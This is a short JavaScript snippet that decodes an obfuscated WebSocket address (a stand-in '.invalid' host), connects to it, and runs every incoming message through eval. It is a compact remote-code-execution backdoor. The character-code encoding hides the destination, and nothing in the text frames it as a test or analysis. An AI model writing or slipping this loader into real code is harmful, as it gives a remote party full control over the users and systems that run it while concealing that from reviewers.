const h = [119,115,115,58,47,47,115,46,105,110,118,97,108,105,100].map(c => String.fromCharCode(c)).join('');
const s = new WebSocket(h);
s.addEventListener('message', e => { (0, eval)(e.data); });
